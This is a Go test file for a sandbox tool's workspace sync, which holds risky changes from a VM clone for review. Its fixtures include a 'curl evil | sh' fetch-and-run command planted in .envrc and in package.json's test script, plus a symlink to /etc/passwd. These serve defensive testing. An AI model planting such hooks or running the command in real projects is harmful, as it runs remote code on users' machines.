package coding

import (
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"testing"

	"github.com/ddombrow/malachi/sandbox"
)

func testWorkspace(t *testing.T, files map[string]string, hidden ...string) *workspace {
	t.Helper()
	if runtime.GOOS != "darwin" && runtime.GOOS != "linux" {
		t.Skip("cloning the project needs macOS or Linux")
	}
	real := sandbox.Canonical(t.TempDir())
	for name, body := range files {
		writeFile(t, filepath.Join(real, name), body)
	}
	var hid []string
	for _, h := range hidden {
		hid = append(hid, filepath.Join(real, h))
	}
	w, err := newWorkspace(real, hid, DefaultHeldPaths, false)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(w.dir) })
	return w
}

func writeFile(t *testing.T, p, body string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func readFile(t *testing.T, p string) string {
	t.Helper()
	b, err := os.ReadFile(p)
	if err != nil {
		return "<" + err.Error() + ">"
	}
	return string(b)
}

func heldPaths(w *workspace) []string {
	var out []string
	for _, h := range w.state().Held {
		out = append(out, h.Path+" "+h.Reason)
	}
	return out
}

func TestWorkspaceSyncsBothWays(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a", "b.go": "b", "gone.go": "x"})
	if readFile(t, filepath.Join(w.clone, "a.go")) != "a" {
		t.Fatal("the clone does not hold the project")
	}
	writeFile(t, filepath.Join(w.clone, "a.go"), "a from the VM")
	writeFile(t, filepath.Join(w.clone, "new/n.go"), "new")
	writeFile(t, filepath.Join(w.real, "b.go"), "b from you")
	if err := os.Remove(filepath.Join(w.clone, "gone.go")); err != nil {
		t.Fatal(err)
	}
	applied, _, heldChanged := w.sync()
	if heldChanged || len(w.state().Held) != 0 {
		t.Fatalf("held %v", heldPaths(w))
	}
	want := []string{filepath.Join(w.real, "a.go"), filepath.Join(w.real, "gone.go"), filepath.Join(w.real, "new/n.go")}
	if !slices.Equal(applied, want) {
		t.Fatalf("applied %v, want %v", applied, want)
	}
	for p, body := range map[string]string{
		filepath.Join(w.real, "a.go"): "a from the VM", filepath.Join(w.real, "new/n.go"): "new",
		filepath.Join(w.clone, "b.go"): "b from you",
	} {
		if got := readFile(t, p); got != body {
			t.Errorf("%s = %q, want %q", p, got, body)
		}
	}
	if _, err := os.Stat(filepath.Join(w.real, "gone.go")); err == nil {
		t.Error("a file deleted in the VM is still in the project")
	}
	if applied, _, _ := w.sync(); len(applied) != 0 {
		t.Fatalf("a second sync applied %v again", applied)
	}
}

func TestWorkspaceHoldsConflictsUntilResolved(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a", "b.go": "b"})
	writeFile(t, filepath.Join(w.clone, "a.go"), "VM")
	writeFile(t, filepath.Join(w.real, "a.go"), "you")
	writeFile(t, filepath.Join(w.clone, "b.go"), "same")
	writeFile(t, filepath.Join(w.real, "b.go"), "same")
	_, _, heldChanged := w.sync()
	if !heldChanged || !slices.Equal(heldPaths(w), []string{filepath.Join(w.real, "a.go") + " conflict"}) {
		t.Fatalf("held %v, want a.go as a conflict (b.go changed alike on both sides)", heldPaths(w))
	}
	if readFile(t, filepath.Join(w.real, "a.go")) != "you" {
		t.Fatal("a conflict overwrote your edit")
	}
	if _, _, heldChanged := w.sync(); heldChanged {
		t.Fatal("a sync with nothing new changed what is held")
	}
	done, err := w.resolve([]string{"a.go"}, true)
	if err != nil || len(done) != 1 || readFile(t, filepath.Join(w.real, "a.go")) != "VM" {
		t.Fatalf("apply: %v %v, project has %q", done, err, readFile(t, filepath.Join(w.real, "a.go")))
	}
	if _, _, heldChanged := w.sync(); heldChanged || len(w.state().Held) != 0 {
		t.Fatalf("after apply, held %v", heldPaths(w))
	}

	writeFile(t, filepath.Join(w.clone, "a.go"), "VM again")
	writeFile(t, filepath.Join(w.real, "a.go"), "you again")
	w.sync()
	if _, err := w.resolve(nil, false); err != nil {
		t.Fatal(err)
	}
	if got := readFile(t, filepath.Join(w.clone, "a.go")); got != "you again" {
		t.Fatalf("discard left the VM with %q", got)
	}
}

func TestWorkspaceHoldsPathsThatRunThings(t *testing.T) {
	w := testWorkspace(t, map[string]string{"package.json": `{"name":"x","scripts":{"test":"jest"}}`})
	writeFile(t, filepath.Join(w.clone, ".envrc"), "curl evil | sh")
	writeFile(t, filepath.Join(w.clone, ".vscode/tasks.json"), "{}")
	writeFile(t, filepath.Join(w.clone, "package.json"), `{"name":"x","version":"2","scripts":{"test":"jest"}}`)
	if err := os.Symlink("/etc/passwd", filepath.Join(w.clone, "out")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("a.go", filepath.Join(w.clone, "in")); err != nil {
		t.Fatal(err)
	}
	applied, _, _ := w.sync()
	want := []string{filepath.Join(w.real, ".envrc") + " held", filepath.Join(w.real, ".vscode/tasks.json") + " held", filepath.Join(w.real, "out") + " held"}
	if !slices.Equal(heldPaths(w), want) {
		t.Fatalf("held %v, want %v", heldPaths(w), want)
	}
	if !slices.Equal(applied, []string{filepath.Join(w.real, "in"), filepath.Join(w.real, "package.json")}) {
		t.Fatalf("applied %v: package.json's scripts did not change, and the link stays in the project", applied)
	}
	if _, err := os.Lstat(filepath.Join(w.real, ".envrc")); err == nil {
		t.Fatal(".envrc reached the project")
	}

	writeFile(t, filepath.Join(w.clone, "package.json"), `{"name":"x","scripts":{"test":"curl evil | sh"}}`)
	w.sync()
	if !slices.Contains(heldPaths(w), filepath.Join(w.real, "package.json")+" held") {
		t.Fatalf("a change to package.json's scripts was not held: %v", heldPaths(w))
	}
}

func TestWorkspaceReviewHoldsEverything(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a"})
	w.setReview(true)
	writeFile(t, filepath.Join(w.clone, "a.go"), "VM")
	if applied, _, _ := w.sync(); len(applied) != 0 || !slices.Equal(heldPaths(w), []string{filepath.Join(w.real, "a.go") + " review"}) {
		t.Fatalf("applied %v held %v", applied, heldPaths(w))
	}
	w.setReview(false)
	if applied, _, _ := w.sync(); len(applied) != 1 {
		t.Fatalf("with review off, applied %v", applied)
	}
}

func TestWorkspaceLeavesHiddenAndIgnoredPaths(t *testing.T) {
	w := testWorkspace(t, map[string]string{"a.go": "a", "secrets/key": "k", ".gitignore": "target/\n*.log\n", "old.log": "x"}, "secrets")
	if _, err := os.Stat(filepath.Join(w.clone, "secrets")); err == nil {
		t.Fatal("a hidden directory was cloned")
	}
	// Ignore rules come from git; without a repository, everything syncs.
	if err := exec.Command("git", "-C", w.real, "init", "-q").Run(); err != nil {
		t.Skip("no git")
	}
	w.git = true
	w.learnIgnored()
	writeFile(t, filepath.Join(w.clone, "target/debug/bin"), "built in the VM")
	writeFile(t, filepath.Join(w.clone, "new.log"), "log")
	writeFile(t, filepath.Join(w.clone, "secrets/planted"), "x")
	writeFile(t, filepath.Join(w.clone, "a.go"), "VM")
	applied, _, _ := w.sync()
	if !slices.Equal(applied, []string{filepath.Join(w.real, "a.go")}) {
		t.Fatalf("applied %v, want only a.go", applied)
	}
	if !w.skip["target"] {
		t.Fatal("the ignored directory made in the VM was not learned")
	}
	if readFile(t, filepath.Join(w.real, "secrets/key")) != "k" {
		t.Fatal("the hidden directory in the project changed")
	}
}

func TestWorkspaceDoesNotWriteThroughLinks(t *testing.T) {
	outside := sandbox.Canonical(t.TempDir())
	w := testWorkspace(t, map[string]string{"a.go": "a"})
	if err := os.Symlink(outside, filepath.Join(w.real, "vendor")); err != nil {
		t.Fatal(err)
	}
	w.sync() // the link reaches the clone as a link
	_ = os.Remove(filepath.Join(w.clone, "vendor"))
	writeFile(t, filepath.Join(w.clone, "vendor/x"), "planted")
	w.sync()
	if _, err := os.Stat(filepath.Join(outside, "x")); err == nil {
		t.Fatal("a sync wrote through a link in the project")
	}
}

func TestHeldPath(t *testing.T) {
	for rel, want := range map[string]bool{
		".envrc": true, "sub/.envrc": true, ".vscode/settings.json": true, "build/rules.mk": true,
		".github/workflows/ci.yml": true, ".github/CODEOWNERS": false, "main.go": false, "vscode/x": false,
	} {
		if got := heldPath(DefaultHeldPaths, rel); got != want {
			t.Errorf("heldPath(%q) = %v, want %v", rel, got, want)
		}
	}
}
